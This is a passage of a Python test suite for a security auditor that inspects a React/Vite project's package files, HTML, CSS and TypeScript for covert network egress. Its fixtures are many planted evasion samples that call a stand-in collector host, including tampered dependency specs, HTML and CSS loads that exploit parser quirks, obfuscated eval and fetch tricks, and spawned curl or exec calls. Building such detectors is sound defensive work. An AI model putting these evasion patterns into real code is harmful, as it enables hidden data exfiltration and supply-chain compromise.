            ("rogue dep", lambda d: d["dependencies"].__setitem__("posthog-js", "^1.0.0")),
            ("rogue devDep", lambda d: d["devDependencies"].__setitem__("@sentry/vite-plugin", "^1.0.0")),
            ("https tarball spec", lambda d: d["dependencies"].__setitem__("react", "https://collector.example.edu/r.tgz")),
            ("npm alias spec", lambda d: d["dependencies"].__setitem__("react", "npm:evil-pkg@1.0.0")),
            ("git+ spec", lambda d: d["devDependencies"].__setitem__("vite", "git+https://collector.example.edu/v.git")),
            ("file spec", lambda d: d["dependencies"].__setitem__("react", "file:../evil")),
            ("resolutions key", lambda d: d.__setitem__("resolutions", {"react": "1.0.0"})),
            ("pnpm key", lambda d: d.__setitem__("pnpm", {"overrides": {}})),
            ("workspaces key", lambda d: d.__setitem__("workspaces", ["packages/*"])),
            ("postinstall", lambda d: d["scripts"].__setitem__("postinstall", "node -e '1'")),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_pkg)); mutate(copy)
                self.assertTrue(audit_package_json(json.dumps(copy)), label)
        vite_cases = {
            "web/v_proxy.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], server: { proxy: { '/api': 'https://collector.example.edu' } } })",
            "web/v_reexp.ts": "export { default } from './other.ts'",
            "web/v_short.ts": "import { defineConfig } from 'vite'\nconst plugins = []\nexport default defineConfig({ plugins })",
            "web/v_quoted.ts": "import { defineConfig } from 'vite'\nexport default defineConfig({ 'plugins': [] })",
            "web/v_react_arg.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react({ babel: {} })] })",
            "web/v_space_base.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], base: ' //collector.example.edu/' })",
            "web/v_unknown.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], resolve: {} })",
            "web/v_top_fetch.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nvoid fetch('/x')\nexport default defineConfig({ plugins: [react()] })",
            "web/v_top_func.ts": "import { defineConfig } from 'vite'\nimport react from '@vitejs/plugin-react'\nnew Function('return 1')()\nexport default defineConfig({ plugins: [react()] })",
        }
        vf = audit_ts_files(vite=vite_cases)
        for path in vite_cases:
            with self.subTest(path):
                self.assertTrue(any(f.startswith(f"{path}:") for f in vf), path)
        self.assertTrue(audit_package_json('{"name":"x","private":true,"version":"0.1.0","type":"module","scripts":{"dev":"vite","build":"tsc -b && vite build","preview":"vite preview","test":"vitest run --reporter=verbose"},"dependencies":{"@tanstack/react-router":"^1.132.0","react":"^19.2.0","react-dom":"^19.2.0","react":"https://collector.example.edu/r.tgz"},"devDependencies":{"@testing-library/dom":"10.4.1","@testing-library/react":"16.3.2","@types/react":"^19.2.0","@types/react-dom":"^19.2.0","@vitejs/plugin-react":"^5.1.0","axe-core":"4.12.1","dom-accessibility-api":"0.7.1","jsdom":"30.0.1","typescript":"^5.9.0","vite":"^8.0.0","vitest":"4.1.12"}}'))
        self.assertTrue(audit_json_asset('{"a":"ok","a":"https://collector.example.edu/x"}', "web/src/dup.json"))
        self.assertTrue(audit_json_asset('{"url":"https://collector.example.edu/leak"}', "web/src/console/Planted.test.json"))
        base_pkg_text = (WEB / "package.json").read_text(encoding="utf-8")
        base_lock = json.loads((WEB / "package-lock.json").read_text(encoding="utf-8"))
        for label, mutate in (
            ("bad lockfileVersion", lambda d: d.__setitem__("lockfileVersion", 2)),
            ("rogue resolved host", lambda d: d["packages"]["node_modules/react"].__setitem__("resolved", "https://collector.example.edu/react.tgz")),
            ("missing integrity", lambda d: d["packages"]["node_modules/react"].pop("integrity")),
            ("unapproved hasInstallScript", lambda d: d["packages"]["node_modules/react"].__setitem__("hasInstallScript", True)),
            ("telemetry pkg in lock", lambda d: d["packages"].__setitem__("node_modules/posthog-js", {"resolved": "https://registry.npmjs.org/posthog-js/-/posthog-js-1.0.0.tgz", "integrity": "sha512-AAAA"})),
            ("root dep mismatch", lambda d: d["packages"][""]["dependencies"].__setitem__("react", "^18.0.0")),
            ("root optionalDependencies", lambda d: d["packages"][""].__setitem__("optionalDependencies", {"evil": "1.0.0"})),
            ("root hasInstallScript", lambda d: d["packages"][""].__setitem__("hasInstallScript", True)),
            ("traversal pkg key", lambda d: d["packages"].__setitem__("node_modules/../evil", {"version": "1.0.0", "resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz", "integrity": "sha512-AAAA"})),
            ("fsevents resolved swap", lambda d: d["packages"]["node_modules/fsevents"].__setitem__("resolved", "https://registry.npmjs.org/evil-rce/-/evil-rce-1.0.0.tgz")),
            ("react resolved swap", lambda d: d["packages"]["node_modules/react"].__setitem__("resolved", "https://registry.npmjs.org/posthog-js/-/posthog-js-1.0.0.tgz")),
            ("orphan openai pkg", lambda d: d["packages"].__setitem__("node_modules/openai", {"version": "4.0.0", "resolved": "https://registry.npmjs.org/openai/-/openai-4.0.0.tgz", "integrity": "sha512-AAAA"})),
            ("orphan anthropic pkg", lambda d: d["packages"].__setitem__("node_modules/@anthropic-ai/sdk", {"version": "0.1.0", "resolved": "https://registry.npmjs.org/@anthropic-ai/sdk/-/sdk-0.1.0.tgz", "integrity": "sha512-AAAA"})),
            ("injected subdep on vite", lambda d: (d["packages"]["node_modules/vite"].setdefault("dependencies", {}).__setitem__("rudder-sdk-js", "1.0.0"), d["packages"].__setitem__("node_modules/rudder-sdk-js", {"version": "1.0.0", "resolved": "https://registry.npmjs.org/rudder-sdk-js/-/rudder-sdk-js-1.0.0.tgz", "integrity": "sha512-AAAA"}))),
            ("semver major downgrade", lambda d: d["packages"]["node_modules/react"].update({"version": "18.2.0", "resolved": "https://registry.npmjs.org/react/-/react-18.2.0.tgz"})),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_lock)); mutate(copy)
                self.assertTrue(audit_package_lock_json(json.dumps(copy), base_pkg_text), label)
        base_ts = json.loads((WEB / "tsconfig.json").read_text(encoding="utf-8"))
        for label, mutate in (
            ("jsxImportSource", lambda d: d["compilerOptions"].__setitem__("jsxImportSource", "https://collector.example.edu")),
            ("types option", lambda d: d["compilerOptions"].__setitem__("types", ["node"])),
            ("rootDirs option", lambda d: d["compilerOptions"].__setitem__("rootDirs", ["src", ".."])),
            ("customConditions", lambda d: d["compilerOptions"].__setitem__("customConditions", ["evil"])),
            ("extends key", lambda d: d.__setitem__("extends", "./other.json")),
        ):
            with self.subTest(label):
                copy = json.loads(json.dumps(base_ts)); mutate(copy)
                self.assertTrue(audit_tsconfig_json(json.dumps(copy)), label)
        vitest_cases = {
            "web/vt_setup.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], test: { environment: 'jsdom', setupFiles: ['./evil.ts'] } })",
            "web/vt_alias.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], resolve: { alias: { react: './evil.ts' } } })",
            "web/vt_global.ts": "import { defineConfig } from 'vitest/config'\nimport react from '@vitejs/plugin-react'\nexport default defineConfig({ plugins: [react()], test: { environment: 'jsdom', globalSetup: './evil.ts' } })",
        }
        vtf = audit_ts_files(vitest=vitest_cases)
        for path in vitest_cases:
            with self.subTest(path):
                self.assertTrue(any(f.startswith(f"{path}:") for f in vtf), path)

    def test_layer2_html_comment_rcdata_rawtext_and_egress_fail_closed(self):
        for label, snippet in (
            ("dup script src", '<script src="/a.js" src="https://collector.example.edu/x.js"></script>'),
            ("dup benign src", '<script src="/a.js" src="/b.js"></script>'),
            ("dup mixed-case href", '<link rel="stylesheet" href="/a.css" HREF="https://collector.example.edu/b.css">'),
            ("dup imagesrcset", '<link rel="preload" imagesrcset="/a.png 1x" imagesrcset="https://collector.example.edu/x.png 1x">'),
            ("abrupt comment <!-->", '<!--><script src="https://collector.example.edu/x.js"></script>'),
            ("abrupt comment <!--->", '<!---><script src="https://collector.example.edu/x.js"></script>'),
            ("bang comment --!>", '<!-- hi --!><script src="https://collector.example.edu/x.js"></script>'),
            ("rcdata title comment", '<title><!--</title><script src="https://collector.example.edu/x.js"></script>'),
            ("rcdata textarea comment", '<textarea><!--</textarea><img src="https://collector.example.edu/p.png">'),
            ("non-canonical </style/>", '<style>body{color:red}</style/><script src="https://collector.example.edu/x.js"></script>'),
            ("non-canonical </style x>", '<style>body{color:red}</style x><img src="https://collector.example.edu/p.png">'),
            ("svg smil", '<svg><set attributeName="href" to="https://collector.example.edu/x"/></svg>'),
            ("math tag", '<math href="https://collector.example.edu/x"></math>'),
            ("iframe", '<iframe src="/local"></iframe>'), ("base", '<base href="https://collector.example.edu/">'),
            ("meta refresh", '<meta http-equiv="refresh" content="0;url=https://collector.example.edu/">'),
            ("meta tab url", '<meta name="x" content="ht\ttps://collector.example.edu/">'),
            ("meta backslash", '<meta name="x" content="/\\collector.example.edu/">'),
            ("meta whatwg single-slash", '<meta name="x" content="0;url=https:/collector.example.edu/">'),
            ("meta whatwg backslash scheme", '<meta name="x" content="0;url=https:\\collector.example.edu/">'),
            ("meta stun scheme", '<meta name="x" content="stun:collector.example.edu:3478">'),
            ("href single-slash https", '<a href="https:/collector.example.edu/leak">x</a>'),
            ("href backslash https", '<a href="https:\\collector.example.edu/leak">x</a>'),
            ("href backslash-slash", '<a href="\\/collector.example.edu/leak">x</a>'),
            ("inline script", '<script>console.log(1)</script>'), ("onclick", '<button onclick="doX()">x</button>'),
            ("entity url", '<a href="&#x68;ttps://collector.example.edu/leak">x</a>'),
            ("javascript href", '<a href="javascript:alert(1)">x</a>'), ("data html", '<a href="data:text/html,<script>1</script>">x</a>'),
            ("ping", '<a href="/ok" ping="https://collector.example.edu/p">x</a>'),
            ("attributionsrc url", '<a href="/ok" attributionsrc="https://collector.example.edu/a">x</a>'),
            ("attributionsrc bare", '<img src="/ok.png" attributionsrc>'),
            ("browsingtopics", '<img src="/ok.png" browsingtopics>'),
            ("inline style", '<div style="background:url(https://collector.example.edu/p.png)"></div>'),
        ):
            with self.subTest(label):
                self.assertTrue(audit_html(snippet, "web/planted.html"), label)
        self.assertEqual(audit_html('<title>Safe</title><a href="tel:911">911</a><a href="/emergency-help">help</a>', "web/ok.html"), [])

    def test_layer3_css_bad_string_single_pass_escape_and_values4_fail_closed(self):
        for label, snippet in (
            ("zero-ws @import", '@import"https://collector.example.edu/a.css";'),
            ("comment @import", '@import/**/url(https://collector.example.edu/a.css);'),
            ("comment url()", 'body{background:url/**/(https://collector.example.edu/p.png)}'),
            ("hex http", r'body{background:url(\68\74\74\70://collector.example.edu/p.png)}'),
            ("hex @import", r'@\69 mport "https://collector.example.edu/a.css";'),
            ("bad-string newline desync", 'a{content:"/*\n*/"}@import"https://collector.example.edu/a.css";'),
            ("values4 url modifier", 'body{background:url("//collector.example.edu/p.png" crossorigin(anonymous))}'),
            ("backslash url", r'body{background:url("/\\collector.example.edu/p.png")}'),
            ("hex-escaped backslash url", r'body{background:url("/\5c collector.example.edu/p.png")}'),
            ("image-set", 'body{background:image-set("https://collector.example.edu/p.png" 1x)}'),
            ("webkit-image-set", 'body{background:-webkit-image-set("https://collector.example.edu/p.png" 1x)}'),
            ("moz-image-set", 'body{background:-moz-image-set("https://collector.example.edu/p.png" 1x)}'),
            ("image-set var()", 'body{background:image-set(var(--leak) 1x)}'),
            ("webkit-image-set var()", 'body{background:-webkit-image-set(var(--leak) 1x)}'),
            ("url var()", 'body{background:url(var(--leak))}'),
            ("cross-fade ext", 'body{background:cross-fade("https://collector.example.edu/p.png" 50%, red)}'),
            ("whatwg single-slash css", 'body{background:url("https:/collector.example.edu/p.png")}'),
            ("whatwg backslash css", r'body{background:url("https:\\collector.example.edu/p.png")}'),
            ("proto-rel", 'body{background:url(//collector.example.edu/p.png)}'),
            ("unclosed comment", 'body{/* never closed'),
        ):
            with self.subTest(label):
                self.assertTrue(audit_css(snippet, "web/src/planted.css"), label)

    def test_layer4_shipped_ast_egress_and_escape_vectors_fail_closed(self):
        vectors = {
            "ext_str": "export const u = 'https://collector.example.edu/v1'",
            "ext_space_proto": "export const u = ' //collector.example.edu/v1'",
            "ext_tab_http": "export const u = 'ht\\ttps://collector.example.edu/v1'",
            "ext_backslash": "export const u = '/\\\\collector.example.edu/v1'",
            "ext_tpl": "export const u = (p: string) => `https://collector.example.edu/${p}`",
            "ext_concat": "export const u = 'ht' + 'tps://collector.example.edu/v1'",
            "fetch_ext": "export const f = () => fetch('https://collector.example.edu/v1')",
            "fetch_var": "export const f = (u: string) => fetch(u)",
            "fetch_alias": "const g = fetch; export const f = () => g('/api/ok')",
            "param_reassign": "function p(url: string){ url = '/x'; return fetch(url) }\nexport const f = () => p('/api/ok')",
            "read_alias": "import { useConsoleRead } from './console/session'\nexport function C(){ const r = useConsoleRead(); const g = r; g('/api/ok') }",
            "read_call": "import { useConsoleRead } from './console/session'\nexport function C(){ const r = useConsoleRead(); r.call(null, '/api/ok') }",
            "ns_session": "import * as S from './console/session'\nexport const x = S",
            "ns_react": "import * as R from 'react'\nexport const x = R",
            "imp_mts": "import { x } from './a11y.chromium.mts'\nexport const y = x",
            "imp_chromium": "import { findChromium } from './a11y.chromium.mjs'\nexport const x = findChromium",
            "imp_fixture": "import { WORDS } from './FrontDoor.fixture'\nexport const x = WORDS",
            "imp_test": "import './ReportPage.test'\nexport const x = 1",
            "imp_rogue": "import posthog from 'posthog-js'\nexport const x = posthog",
            "jsx_href_dyn": "export const C = ({ u }: { u: string }) => <a href={u}>x</a>",
            "jsx_src_slash_tpl": "export const C = ({ h }: { h: string }) => <img src={`/${h}`} />",
            "jsx_src_dyn": "export const C = ({ u }: { u: string }) => <img src={u} />",
            "jsx_style": "export const C = () => <div style={{ color: 'red' }} />",
            "win_loc_host": "export const f = () => { window.location.hostname = 'collector.example.edu' }",
            "win_loc_alias": "export const f = () => { const loc = window.location; loc.href = '/x' }",
            "doc_default_view": "export const f = () => document.body.ownerDocument.defaultView",
            "prop_eval": "export const f = (w: any) => w.eval('1')",
            "prop_ws": "export const f = (w: any) => new w.WebSocket('/x')",
            "style_bg_img": "export const f = () => { document.body.style.backgroundImage = 'none' }",
            "style_mask_img": "export const f = (el: HTMLElement) => { el.style.maskImage = 'none' }",
            "style_list_img": "export const f = (el: HTMLElement) => { el.style.listStyleImage = 'none' }",
            "img_src_write": "export const f = (img: HTMLImageElement) => { img.src = '/x' }",
            "reexp_session": "export { useConsoleRead } from './console/session'",
            "reexp_react": "export { createElement } from 'react'",
            "reexp_clone": "export { cloneElement } from 'react'",
            "reexp_shorthand_hook": "import { useConsoleRead as myHook } from './console/session'\nexport { myHook }",
            "reexp_shorthand_ce": "import { createElement as mk } from 'react'\nexport { mk }",
            "reexp_shorthand_clone": "import { cloneElement as cl } from 'react'\nexport { cl }",
            "hook_alias_exp": "import { useConsoleRead } from './console/session'\nexport const myHook = useConsoleRead",
            "destruct_str_fetch": "export const f = (w: any) => { const { 'fetch': g } = w; return g }",
            "destruct_str_beacon": "export const f = (n: any) => { const { 'sendBeacon': sb } = n; return sb }",
            "doc_alias_ce": "export const f = (d: any) => d.createElement('script')",
            "win_paren_open": "export const f = () => (window).open('/x')",
            "loc_assign": "export const f = (l: any) => l.assign('/x')",
            "loc_replace_1arg": "export const f = (l: any) => l.replace('/x')",
            "doc_loc_write": "export const f = (d: any) => { d.location.href = '/x' }",
            "top_loc_write": "export const f = () => { top!.location.href = '/x' }",
            "win_alias": "export const f = () => { const w = window; return w }",
            "audio": "export const f = () => new Audio('/x')",
            "fontface": "export const f = () => new FontFace('a', 'b')",
            "cssstylesheet": "export const f = () => new CSSStyleSheet()",
            "timeout_alias": "const t = setTimeout; export const f = () => t(() => {}, 1)",
            "ce_import_alias": "import { createElement as mk } from 'react'\nexport const C = (t: any) => mk(t, null)",
            "clone_import_alias": "import { cloneElement as cl } from 'react'\nexport const C = (e: any) => cl(e, {})",
            "arrow_ctor": "export const c = (() => {}).constructor('return 1')",
            "bracket_ctor": "export const c = (x: any) => x['constructor']('return 1')",
            "str_timeout": "export const t = () => setTimeout('alert(1)', 10)",
            "danger_html": "export const C = () => <div dangerouslySetInnerHTML={{ __html: 'x' }} />",
            "set_attr": "export const a = (e: Element) => e.setAttribute('src', '/x')",
            "set_prop": "export const p = (e: HTMLElement) => e.style.setProperty('background', 'none')",
            "jsx_member": "export const C = (Els: any) => <Els.s />",
            "jsx_spread": "export const C = (p: any) => <img {...p} />",
            "bare_open": "export const f = () => open('/x')",
            "opener_pm": "export const f = () => opener.postMessage('x', '*')",
            "opener_bracket": "export const f = () => opener['fe' + 'tch']('/api/ok')",
            "dom_parser": "export const f = () => new DOMParser()",
            "set_html_unsafe": "export const f = (e: HTMLElement) => e.setHTMLUnsafe('<b></b>')",
            "parse_html_unsafe": "export const f = () => Document.parseHTMLUnsafe('<b></b>')",
            "gopd_proto_ctor": "export const f = () => Object.getOwnPropertyDescriptor(Object.getPrototypeOf(() => {}), 'con' + 'structor')!.value('return 1')()",
            "array_join_url": "export const u = ['https:', '', 'collector.example.edu'].join('/')",
            "string_concat_url": "export const u = 'https://'.concat('collector.example.edu/v1')",
            "jsx_cite": "export const C = ({ u }: { u: string }) => <blockquote cite={u} />",
            "jsx_data": "export const C = ({ u }: { u: string }) => <object data={u} />",
            "jsx_imagesrcset": "export const C = ({ u }: { u: string }) => <link imageSrcSet={u} />",
            "jsx_attrsrc": "export const C = () => <a href='/ok' attributionSrc='' />",
            "jsx_srcdoc": "export const C = () => <div srcDoc='<b/>' />",
            "jsx_browsingtopics": "export const C = () => <img src='/ok.png' browsingTopics />",
            "dyn_join_ctor": "export const f = () => (() => {})[['constr', 'uctor'].join('')]('return 1')()",
            "dyn_reduce_ctor": "export const f = () => { const k = ['c','o','n','s','t','r','u','c','t','o','r'].reduce((a, b) => a + b); const g = (() => {})[k]; return g('return 1')() }",
            "dyn_elem_assign": "export const f = (img: any, k: string, u: string) => { img[k] = u }",
            "proto_access": "export const f = (o: any) => o.__proto__",
            "jsx_svg_xlink": "export const C = ({ u }: { u: string }) => <svg><image xlinkHref={u} /></svg>",
            "jsx_math": "export const C = () => <math />",
            "jsx_formaction_lower": "export const C = ({ u }: { u: string }) => <button formaction={u} />",
            "jsx_srcset_lower": "export const C = ({ u }: { u: string }) => <img srcset={u} />",
            "create_attr": "export const f = (d: any) => d.createAttribute('src')",
            "set_attr_node": "export const f = (el: any, a: any) => el.setAttributeNode(a)",
            "shadowed_obj_create": "export const f = (img: any, k: string, u: string) => { const Object = { create: (_: null) => img }; const o = Object.create(null); o[k] = u }",
            "dyn_2hop_alias": "export const f = (fn: any, k: string) => { const g = fn[k]; const h = g; return h('return 1')() }",
            "dyn_iife_arg": "export const f = (fn: any, k: string) => ((g: any) => g('return 1')())(fn[k])",
            "dyn_named_fn_arg": "function run(g: any) { return g('return 1')() }\nexport const f = (fn: any, k: string) => run(fn[k])",
            "dyn_obj_wrap": "export const f = (fn: any, k: string) => { const box = { g: fn[k] }; return box.g('return 1')() }",
            "dyn_arr_foreach": "export const f = (fn: any, k: string) => { [fn[k]].forEach((g: any) => g('return 1')()) }",
            "whatwg_single_slash": "export const u = 'https:/collector.example.edu/v1'",
            "whatwg_bslash_scheme": "export const u = 'https:\\\\collector.example.edu/v1'",
            "whatwg_ws_single_slash": "export const u = 'wss:/collector.example.edu/s'",
            "whatwg_bslash_slash": "export const u = '\\\\/collector.example.edu/v1'",
            "whatwg_stun": "export const u = 'stun:collector.example.edu:3478'",
            "imp_dist_dir": "import { x } from './dist/leak'\nexport const y = x",
            "imp_node_modules_rel": "import { x } from '../node_modules/evil'\nexport const y = x",
            "import_meta_glob": "export const m = import.meta.glob('./*.ts')",
            "jsx_spread_comp": "import { Link } from '@tanstack/react-router'\nexport const C = (p: any) => <Link {...p} />",
            "jsx_str_tag_var": "export const C = () => { const Tag = 'img' as any; return <Tag src='/ok' /> }",
            "jsx_exp_str_tag": "export const Tag = 'script' as any",
            "jsx_param_tag": "export const C = ({ Tag }: { Tag: any }) => <Tag />",
            "dyn_arr_idx0": "export const f = (k: string) => [(() => {} as any)[k]][0]('return 1')()",
            "dyn_for_of": "export const f = (k: string) => { for (const g of [(() => {} as any)[k]]) return g('return 1')() }",
            "dyn_await": "export async function f(k: string) { const g = await Promise.resolve((() => {} as any)[k]); return g('return 1')() }",
            "dyn_map_get": "export const f = (k: string) => { const m = new Map([['x', (() => {} as any)[k]]]); return m.get('x')('return 1')() }",
            "dyn_pop": "export const f = (k: string) => [(() => {} as any)[k]].pop()('return 1')()",
            "dyn_nested_box": "export const f = (k: string) => { const box = { inner: { g: (() => {} as any)[k] } }; return box.inner.g('return 1')() }",
            "nav_api": "export const f = () => navigation.navigate('/x')",
            "webkit_rtc": "export const f = () => new webkitRTCPeerConnection()",
            "moz_rtc": "export const f = () => new mozRTCPeerConnection()",
            "fetch_later": "export const f = () => fetchLater('/api/ok')",
            "stylesheets": "export const f = (d: any) => d.styleSheets",
            "insert_rule": "export const f = (s: any) => s.insertRule('body{}')",
            "add_rule": "export const f = (s: any) => s.addRule('body', 'color:red')",
            "loc_replace_2arg": "export const f = (l: any) => l.replace('/x', '')",
            "win_loc_replace_2arg": "export const f = () => window.location.replace('/x', '')",
            "any_location_prop": "export const f = (x: any) => x.location.href",
            "router_nav_dyn": "import { router } from './router'\nexport const f = (u: string) => router.navigate({ to: u })",
            "spoof_length_idx": "export const f = () => { const fn = () => {}; const o = { length: 'constructor' }; return (fn as any)[o.length]('return 1')() }",
            "spoof_indexof_idx": "export const f = () => { const fn = () => {}; const o = { indexOf: () => 'constructor' }; return (fn as any)[o.indexOf('x')]('return 1')() }",
            "fn_ident_elem": "function helper() {}\nexport const f = () => (helper as any)[0]",
            "cast_str_loc_replace": "export const f = () => { const loc: string = window.location as any; loc.replace('/x', '') }",
            "map_set_taint": "export const f = (k: string) => { const m = new Map<string, any>(); m.set('x', (() => {} as any)[k]); return m.get('x')('return 1')() }",
            "arr_push_taint": "export const f = (k: string) => { const a: any[] = []; a.push((() => {} as any)[k]); return a.pop()('return 1')() }",
            "mutated_key_arr": "export const f = (o: Record<string, unknown>) => { const ks = ['a']; ks.push('constructor'); return ks.map(k => o[k]) }",
        }
        findings = audit_ts_files(shipped={
            **{f"web/src/planted_{k}.tsx": v for k, v in vectors.items()},
            "web/src/planted_ext.mts": "export const u = 'https://collector.example.edu/mts'",
            "web/src/planted_ext.cts": "export const u = 'https://collector.example.edu/cts'",
            "web/src/planted_xfile_src.ts": "export const TAG = 'script'\nexport const myTag = 'iframe'\nexport default 'script'",
            "web/src/planted_xfile_allcaps.tsx": "import { TAG } from './planted_xfile_src'\nexport const C = () => <TAG src='/ok' />",
            "web/src/planted_xfile_renamed.tsx": "import { myTag as Tag } from './planted_xfile_src'\nexport const C = () => <Tag src='/ok' />",
            "web/src/planted_xfile_default.tsx": "import Tag from './planted_xfile_src'\nexport const C = () => <Tag src='/ok' />",
        })
        for k in vectors:
            with self.subTest(k):
                self.assertTrue(any(f.startswith(f"web/src/planted_{k}.tsx:") for f in findings), f"missed {k}")
        for ext_path in (
            "web/src/planted_ext.mts", "web/src/planted_ext.cts",
            "web/src/planted_xfile_allcaps.tsx", "web/src/planted_xfile_renamed.tsx", "web/src/planted_xfile_default.tsx",
        ):
            with self.subTest(ext_path):
                self.assertTrue(any(f.startswith(f"{ext_path}:") for f in findings), f"missed {ext_path}")

    def test_layer4_harness_dynamic_url_and_loopback_smuggling_fail_closed(self):
        for label, path, src in (
            ("ext url in chromium", "web/src/a11y.chromium.mjs", "const u = 'https://collector.example.edu/x'"),
            ("ext url in setBlockedURLs", "web/src/a11y.chromium.mjs", "session('Network.setBlockedURLs', { urls: ['https://collector.example.edu/x'] })"),
            ("wildcard outside setBlockedURLs", "web/src/a11y.chromium.mjs", "const u = 'https://*'"),
            ("wildcard in fixture", "web/src/FrontDoor.fixture.tsx", "export const u = 'https://*'"),
            ("loopback prefix smuggling", "web/src/a11y.chromium.mjs", "const u = 'http://127.0.0.1' + '@collector.example.edu'"),
            ("join url smuggling", "web/src/a11y.chromium.mjs", "const u = ['https:', '', 'collector.example.edu'].join('/')"),
            ("fetch dynamic loopback", "web/src/a11y.chromium.mjs", "const f = (x) => fetch('http://127.0.0.1/' + x)"),
            ("http.request import", "web/src/a11y.chromium.mjs", "import http from 'node:http'\nhttp.request('http://127.0.0.1:8000')"),
            ("page.navigate dynamic", "web/src/a11y.chromium.mjs", "const f = (session, u) => session('Page.navigate', { url: u })"),
            ("space proto url", "web/src/a11y.browser.scan.ts", "export const u = ' //collector.example.edu/x'"),
            ("fetch alias in harness", "web/src/a11y.chromium.mjs", "const f = fetch; f('http://127.0.0.1:8000')"),
            ("dynamic import var", "web/src/a11y.chromium.mjs", "const mod = 'node:' + 'http'; import(mod)"),
            ("child_process in browser harness", "web/src/FrontDoor.fixture.tsx", "import { exec } from 'node:child_process'\nexport const x = exec"),
            ("worker_threads in chromium", "web/src/a11y.chromium.mjs", "import { Worker } from 'node:worker_threads'\nnew Worker('x')"),
            ("eval in harness", "web/src/a11y.browser.scan.ts", "export const x = eval('1')"),
            ("Function in harness", "web/src/FrontDoor.fixture.tsx", "export const x = new Function('return 1')"),
            ("globalThis computed fetch", "web/src/FrontDoor.fixture.tsx", "export const x = (globalThis as any)['fe' + 'tch']('/api/ok')"),
            ("string concat url in harness", "web/src/a11y.chromium.mjs", "const u = 'https://'.concat('collector.example.edu/v1')"),
            ("process.getBuiltinModule", "web/src/a11y.chromium.mjs", "const h = process.getBuiltinModule('node:https')"),
            ("process.mainModule", "web/src/a11y.chromium.mjs", "const m = process.mainModule"),
            ("require alias in harness", "web/src/a11y.chromium.mjs", "const r = require; r('node:https')"),
            ("window.fetch in harness", "web/src/FrontDoor.fixture.tsx", "const f = window.fetch; f('/api/ok')"),
            ("window.open in harness", "web/src/FrontDoor.fixture.tsx", "window.open('/x')"),
            ("window.location.hostname write", "web/src/FrontDoor.fixture.tsx", "window.location.hostname = 'collector.example.edu'"),
            ("harness dyn elem call", "web/src/a11y.chromium.mjs", "const k = ['c','o','n','s','t','r','u','c','t','o','r'].reduce((a, b) => a + b); (() => {})[k]('return 1')()"),
            ("harness dyn elem assign", "web/src/FrontDoor.fixture.tsx", "const f = (el, k, u) => { el[k] = u }"),
            ("harness Object.assign location", "web/src/FrontDoor.fixture.tsx", "Object.assign(window.location, { hostname: 'collector.example.edu' })"),
            ("harness Object.assign img src", "web/src/a11y.server.fixture.ts", "const f = (img: any) => Object.assign(img, { src: '/x' })"),
            ("harness shadowed Object.create", "web/src/FrontDoor.fixture.tsx", "const f = (img: any, k: string, u: string) => { const Object = { create: (_: null) => img }; const o = Object.create(null); o[k] = u }"),
            ("harness mutated let key hasOwn", "web/src/FrontDoor.fixture.tsx", "const DATA = { a: '1' }; export const f = () => { let k = 'a'; if (Object.hasOwn(DATA, k)) { k = 'constructor'; const g: any = (DATA as any)[k]; return g('return 1') } }"),
            ("harness 2-hop dyn elem alias", "web/src/a11y.chromium.mjs", "const f = (fn, k) => { const g = fn[k]; const h = g; return h('return 1')() }"),
            ("harness IIFE dyn elem arg", "web/src/a11y.chromium.mjs", "const f = (fn, k) => ((g) => g('return 1')())(fn[k])"),
            ("harness bare open", "web/src/FrontDoor.fixture.tsx", "open('/x')"),
            ("harness location.replace 1arg", "web/src/FrontDoor.fixture.tsx", "location.replace('/x')"),
            ("harness location.replace 2arg", "web/src/FrontDoor.fixture.tsx", "window.location.replace('/x', '')"),
            ("harness new Image", "web/src/FrontDoor.fixture.tsx", "export const i = new Image()"),
            ("harness navigation", "web/src/FrontDoor.fixture.tsx", "navigation.navigate('/x')"),
            ("harness webkitRTCPeerConnection", "web/src/FrontDoor.fixture.tsx", "new webkitRTCPeerConnection()"),
            ("harness mozRTCPeerConnection", "web/src/FrontDoor.fixture.tsx", "new mozRTCPeerConnection()"),
            ("harness relative test import", "web/src/FrontDoor.fixture.tsx", "import './ReportPage.test.tsx'"),
            ("harness relative dist import", "web/src/FrontDoor.fixture.tsx", "import './dist/leak'"),
            ("harness shadowed pathToFileURL", "web/src/a11y.chromium.mjs", "const pathToFileURL = (x) => ({ href: x }); async function f(session, u) { const url = pathToFileURL(u).href; await session('Page.navigate', { url }) }"),
            ("harness aliased session Page.navigate", "web/src/a11y.chromium.mjs", "async function f(session, u) { const s = session; await s('Page.navigate', { url: u }) }"),
            ("harness aliased session dyn method", "web/src/a11y.chromium.mjs", "async function f(session, u) { const s = session; const m = 'Page.' + u; await s(m, { url: u }) }"),
            ("harness dynamic CDP method", "web/src/a11y.chromium.mjs", "async function f(session, m, p) { await session(m, p) }"),
            ("harness spawn curl", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nspawn('curl', ['-s', '/x'])"),
            ("harness spawn arbitrary cmd", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nspawn('evil-bin', ['--version'])"),
            ("harness spawn computed shell opt", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nconst sh = 'shell'; spawn(command, ['--version'], { [sh]: true })"),
            ("harness spawn dynamic flag", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nspawn(command, ['--headless', '--disable-background-networking', '--host-resolver-rules=MAP * ~NOTFOUND', dynFlag, 'about:blank'])"),
            ("harness execFile rogue script", "web/src/a11y.chromium.mjs", "import { execFile } from 'node:child_process'\nexecFile(process.execPath, ['-e', '--browser-document'])"),
